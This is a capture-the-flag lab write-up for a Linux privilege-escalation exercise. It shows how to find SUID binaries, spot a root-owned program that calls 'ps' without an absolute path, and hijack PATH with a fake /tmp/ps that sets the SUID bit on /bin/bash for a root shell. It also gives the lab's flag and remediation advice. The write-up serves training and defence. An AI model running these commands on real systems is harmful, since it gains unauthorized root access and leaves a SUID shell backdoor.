# Writeup — Lab 07: SUID + PATH Hijacking

- **Category:** Privilege Escalation  ·  **Difficulty:** Hard  ·  **Points:** 400
- **Flag:** `NEXIS{suid_path_h1j4ck_pwn}`

## Scenario
A custom binary ships with the SUID bit set (runs as root). The student must
analyze it and abuse how it calls an external command to gain root.

## 1. Find SUID binaries
```bash
find / -perm -4000 -type f 2>/dev/null   # /usr/local/bin/checkproc
```

## 2. Analyze the binary
```bash
strings /usr/local/bin/checkproc    # reveals "ps -ef"
ltrace /usr/local/bin/checkproc     # system("ps -ef")
```
It calls `ps` **by name**, not by absolute path — so `PATH` decides which `ps` runs.

## 3. Hijack PATH
Create a malicious `ps` in a writable directory and put it first on `PATH`:
```bash
printf '#!/bin/bash\nchmod 4755 /bin/bash\n' > /tmp/ps
chmod +x /tmp/ps
export PATH=/tmp:$PATH
/usr/local/bin/checkproc    # runs our ps as root -> sets SUID on bash
/bin/bash -p
cat /root/flag.txt
```

## 4. Flag
```
NEXIS{suid_path_h1j4ck_pwn}
```

## 5. Why it worked
A SUID program that calls a command without an absolute path trusts the caller's
`PATH`, so the attacker substitutes the command and it runs as root.

## 6. Remediation
- Call external commands with absolute paths and a sanitized environment.
- Prefer `execve` with a fixed PATH over `system()`.
- Avoid SUID binaries; use capabilities or a privileged helper with strict input.

## References
- HackTricks — SUID & PATH abuse: https://book.hacktricks.xyz/linux-hardening/privilege-escalation#suid
- GTFOBins: https://gtfobins.github.io/
